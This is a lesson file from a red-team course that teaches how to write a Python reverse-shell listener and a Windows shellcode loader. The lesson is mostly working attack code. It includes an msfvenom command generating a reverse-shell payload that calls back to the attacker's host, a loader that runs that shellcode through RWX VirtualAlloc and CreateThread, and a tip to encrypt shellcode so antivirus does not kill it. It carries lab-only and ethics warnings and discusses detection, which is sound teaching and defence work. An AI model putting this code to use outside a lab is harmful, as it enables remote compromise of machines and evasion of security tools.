---
title: Writing Python Loaders and Listeners
status: draft
level: intermediate
time: 75 min
created: 2026-12-20
prerequisites: [10-payloads/02-msfvenom]
tools: [python3, msfvenom, gcc]
lab-safe: yes
---

# Lesson 10.03 — Writing Python Loaders and Listeners

> After this lesson you can write a small Python TCP listener and a simple shellcode loader, so you understand what the generators produce instead of treating them as black boxes.

## 1. Concept

You've used `nc` and `multi/handler` as listeners and `msfvenom` as a payload factory. Writing tiny versions yourself demystifies both: a **listener** is just a socket that accepts a connection and shuttles bytes to your keyboard; a **loader** is just code that allocates memory, copies shellcode in, and jumps to it. Building them (lab only) teaches the mechanics that evasion and exploit-dev build on.

Analogy: you've been driving an automatic; this lesson opens the hood so the engine isn't a mystery.

New terms (→ `GLOSSARY.md`): **socket**, **shellcode**, **loader**, **ctypes/VirtualAlloc**, **staged callback**.

## 2. Why it matters

- **Defender's view:** understanding how loaders allocate RWX memory and execute shellcode is exactly what behavioural detection watches for (e.g. suspicious `VirtualAlloc`/`CreateThread` sequences).
- **Attacker's view:** custom loaders are the foundation of real evasion (Lesson 09) and connect directly to the exploit-dev track (`05-reverse-engineering/`). It also means you're never stuck without netcat.

## 3. Essential building blocks

| Piece | What it is |
|---------|--------------|
| `socket.socket()` + `bind/listen/accept` | A listener |
| `subprocess` / shuttling stdin↔socket | Making a shell interactive |
| `msfvenom -f c`/`-f py` | Raw shellcode to embed |
| Windows: `ctypes` + `VirtualAlloc`/`RtlMoveMemory`/`CreateThread` | Run shellcode in-process |
| Linux: `mmap` + `ctypes` cast to function | Run shellcode in-process |

## 4. Demonstration

**A minimal Python listener** (a netcat replacement for catching a shell):

```python
#!/usr/bin/env python3
# listener.py — tiny TCP listener for a reverse shell (lab use only).
# Usage: python3 listener.py 0.0.0.0 443
import socket, sys, threading

host, port = sys.argv[1], int(sys.argv[2])
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((host, port)); s.listen(1)
print(f"[+] Listening on {host}:{port}")
conn, addr = s.accept()
print(f"[+] Connection from {addr}")

# pump socket -> screen in a background thread
def recv():
    while True:
        data = conn.recv(4096)
        if not data: break
        sys.stdout.write(data.decode(errors="replace")); sys.stdout.flush()
threading.Thread(target=recv, daemon=True).start()

# pump keyboard -> socket
for line in sys.stdin:
    conn.sendall(line.encode())
```

```text
$ python3 listener.py 0.0.0.0 443
[+] Listening on 0.0.0.0:443
[+] Connection from ('192.168.56.141', 50122)
id
uid=33(www-data) ...
```

**A minimal Windows shellcode loader (concept).** Generate raw shellcode, then load it:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.56.1 LPORT=443 -f py -o sc.py
```

```python
#!/usr/bin/env python3
# loader.py — allocate memory, copy shellcode, run it (Windows, lab only).
import ctypes
from sc import buf                       # 'buf' = raw shellcode from msfvenom -f py

k = ctypes.windll.kernel32
# PAGE_EXECUTE_READWRITE=0x40, MEM_COMMIT|RESERVE=0x3000
ptr = k.VirtualAlloc(0, len(buf), 0x3000, 0x40)
ctypes.windll.kernel32.RtlMoveMemory(ptr, buf, len(buf))
h = k.CreateThread(0, 0, ptr, 0, 0, 0)
k.WaitForSingleObject(h, -1)
```

Run it on your lab Windows VM with a matching handler/listener waiting.

What to notice: the listener is *just a socket plus two pumps*; the loader is *allocate → copy → execute*. That RWX allocation + `CreateThread` pattern is precisely the behaviour EDR flags (Lesson 09.01) — building it is how you learn to both evade and detect it. Keep loaders in your lab; they're malware by definition.

## 5. Hands-on practice

Target: *your lab VMs only.*

1. Save `listener.py`; catch a real reverse shell with it (replace `nc`).
2. Add line-buffering/`rlwrap`-like niceties if you want; note limitations vs a PTY.
3. Generate raw shellcode with `msfvenom -f py`.
4. Build and run the Python loader on your Windows VM; catch the shell.
5. Watch the telemetry the loader generates (tie to 09.01).

## 6. Verification

- [ ] My Python listener caught a reverse shell.
- [ ] I generated raw shellcode and embedded it.
- [ ] My loader executed shellcode and called back.
- [ ] I can describe the allocate→copy→execute pattern.

## 7. Check yourself

1. What are the three jobs of a reverse-shell listener?
2. What three steps does the loader perform?
3. Why is the loader's memory pattern a detection signal?
4. How does this connect to the evasion and exploit-dev tracks?

(Answers at the bottom.)

## 8. Ethics and safety note

A loader that runs arbitrary shellcode *is* malware. Build and run only on machines you own in the lab; never distribute it. This is for understanding, which serves both offense and defense. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Keep `listener.py` in `13-tools/`; record loader experiments and telemetry in `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add payloads 10.03 (python loaders and listeners)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| Listener shows nothing | Payload not stageless/matching | Use a stageless `shell_reverse_tcp`; check LHOST |
| Loader crashes | Arch mismatch | Match `x64` shellcode to 64-bit python/host |
| AV kills loader | Known pattern | See 09; encrypt shellcode, decrypt in memory |
| No interactivity | Not a PTY | Expected; upgrade via 03.04 or use it for staging |

## Further reading

- Python `socket` docs; "Black Hat Python" (loaders); `05-reverse-engineering/` exploit-dev lessons.

## Answers

1. Accept the connection, print incoming data to your screen, and send your keystrokes to the socket.
2. Allocate executable memory, copy the shellcode into it, and execute it (e.g. via a new thread).
3. Allocating RWX memory and immediately executing it (VirtualAlloc+CreateThread) is uncommon in benign code, so EDR watches for it.
4. The loader is the base for evasion techniques (09) and uses the same memory/shellcode concepts as the exploit-dev track (05).
